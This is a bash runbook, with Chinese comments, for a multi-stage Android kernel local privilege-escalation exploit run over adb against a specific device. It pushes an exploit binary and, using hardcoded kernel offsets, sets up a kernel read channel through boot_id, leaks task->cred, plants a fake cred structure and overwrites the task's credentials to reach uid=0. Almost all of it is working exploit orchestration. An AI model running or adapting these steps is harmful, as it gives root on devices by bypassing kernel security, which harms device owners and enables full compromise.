#!/bin/bash
# 判据 B 全流程 runbook（设备回来后逐条跑）
ADB="adb -s 192.168.31.142:5555"; BIN=/tmp/glf.d4      # 43190ccb (A246 自带 fake user_ns)
CH_PC=0x2c4d990          # boot_id 的 .data 槽 - 8
CH_LOGGERS=0x2ba5dc8     # &loggers[0][0]
step(){ echo; echo "=== $* ==="; }
waitdev(){ for t in $(seq 1 40); do timeout 8 $ADB connect >/dev/null 2>&1
  U=$(timeout 8 $ADB shell 'cut -d. -f1 /proc/uptime' 2>/dev/null|tr -d '\r')
  [ -n "$U" ] && [ "$U" -gt 40 ] 2>/dev/null && { echo "[dev] up=${U}s"; return 0; }; sleep 8; done; echo "[dev] TIMEOUT"; return 1; }
prep(){ timeout 90 $ADB push $BIN /data/local/tmp/glfZ >/dev/null 2>&1
  local m=$(md5sum $BIN|cut -d' ' -f1)
  local d=$(timeout 20 $ADB shell 'md5sum /data/local/tmp/glfZ 2>/dev/null'|cut -d' ' -f1|tr -d '\r')
  echo "[md5] local=$m dev=$d"; [ "$m" = "$d" ] || { echo "!! 二进制不一致，停止"; return 1; }
  timeout 20 $ADB shell 'cd /data/local/tmp && rm -f gl12.log' >/dev/null 2>&1; }
run(){ local mode=$1; shift
  timeout 150 $ADB shell "cd /data/local/tmp && $* timeout 45 ./glfZ $mode > oR.txt 2>&1; echo rc=\$?" 2>&1|tail -1; sleep 3; }
bid(){ timeout 20 $ADB shell 'cat /proc/sys/kernel/random/boot_id 2>/dev/null' | tr -d '\r'; }
alive(){ U=$(timeout 20 $ADB shell 'cut -d. -f1 /proc/uptime' 2>/dev/null|tr -d '\r'); echo "[uptime] ${U}s"; [ -n "$U" ] && [ "$U" -gt 40 ]; }

waitdev || exit 1
step "A. CLEAN1 自检（靶=栈内，应无 panic）"
prep || exit 1
run root "G12_CLEAN1=1 G12_R1ONLY=1 G12_R1_PC_SB=0x2ff8 G12_R1_RIGHT=0 G12_TASK_FROM_CUR=1 G12_WALK_SCHED=1 G12_SKIP_TRIGGER=1"
alive || { echo "[A] 仍 panic ⇒ 停"; exit 1; }
timeout 20 $ADB shell 'grep -aE "r1-single|walk-sched" /data/local/tmp/gl12.log|tail -2'

step "B. 装读通道 → boot_id 应变化"
B0=$(bid); echo "[B0] $B0"
run root "G12_CLEAN1=1 G12_R1ONLY=1 G12_R1_PC_REL=$CH_PC G12_R1_RIGHT_REL=$CH_LOGGERS G12_TASK_FROM_CUR=1 G12_WALK_SCHED=1 G12_SKIP_TRIGGER=1"
alive || { echo "[B] 崩了"; exit 1; }
B1=$(bid); echo "[B1] $B1"; [ "$B0" != "$B1" ] && echo "[B] ✅ 读通道生效" || echo "[B] ✗ 未变"

step "C. 读通道指向 &task->cred（泄漏 cred/real_cred）"
run root "G12_CLEAN1=1 G12_R1ONLY=1 G12_R1_PC_REL=$CH_PC G12_R1_RIGHT_CUR=0x7f8 G12_TASK_FROM_CUR=1 G12_WALK_SCHED=1 G12_SKIP_TRIGGER=1"
alive || { echo "[C] 崩了"; exit 1; }
B2=$(bid); echo "[C] boot_id=$B2   ← 16B = {task->cred(被 pc 破坏), task->real_cred}"

step "D. 起 fake cred 载体进程（无需任何读：cred/user_ns/security 全自控）"
timeout 60 $ADB shell 'cd /data/local/tmp && (setsid nohup ./glfZ credstamp > oC.txt 2>&1 &); sleep 2; cat oC.txt; echo "--- addr file ---"; cat gl_cred_addr 2>/dev/null' 2>&1|head -5
CRED=$(timeout 20 $ADB shell 'cat /data/local/tmp/gl_cred_addr 2>/dev/null' | awk '{print $1}' | tr -d '\r')
echo "[D] cred_addr=$CRED"
[ -n "$CRED" ] || { echo "[D] 载体失败 ⇒ 停"; exit 1; }

step "E. 一次写 *(task->cred) = fake_cred，然后看 [ids]"
run root "G12_CLEAN1=1 G12_R1ONLY=1 G12_R1_PC_CUR=0x7f0 G12_R1_RIGHT_CRED=1 G12_TASK_FROM_CUR=1 G12_WALK_SCHED=1 G12_SKIP_TRIGGER=1"
timeout 20 $ADB shell 'grep -aE "\[ids\]|r1-single|after write" /data/local/tmp/oR.txt /data/local/tmp/gl12.log 2>/dev/null | tail -4'
alive && echo "[E] 设备存活；若 [ids] uid=0 ⇒ 判据 B 达成"
